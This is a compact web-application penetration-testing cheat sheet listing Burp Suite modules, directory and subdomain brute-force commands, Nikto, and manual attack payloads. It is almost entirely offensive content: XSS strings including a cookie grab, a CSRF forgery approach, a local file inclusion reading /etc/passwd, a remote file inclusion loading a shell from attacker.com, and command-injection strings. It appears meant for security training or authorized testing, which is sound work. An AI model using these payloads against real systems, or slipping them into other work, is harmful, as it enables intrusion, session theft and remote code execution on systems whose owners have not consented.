
```
# Burp Suite — core web app workflow
# Proxy -> intercept requests
# Spider/Crawl -> map site structure
# Intruder -> automate payload injection across parameters
# Repeater -> manual request tampering

# dirb / gobuster — directory/file brute force
dirb http://target /usr/share/wordlists/dirb/common.txt
gobuster dir -u http://target -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
gobuster dns -d target.com -w subdomains.txt

# Nikto
nikto -h http://target

# XSS — manual payloads
<script>alert(1)</script>
<img src=x onerror=alert(1)>
"><script>alert(document.cookie)</script>

# CSRF — check for missing anti-CSRF token in forms, build a self-submitting
# HTML form with the victim's session still valid

# File inclusion
http://target/index.php?page=../../../../etc/passwd        # LFI
http://target/index.php?page=http://attacker.com/shell.txt # RFI

# Command injection
; whoami
| whoami
`whoami`
$(whoami)
```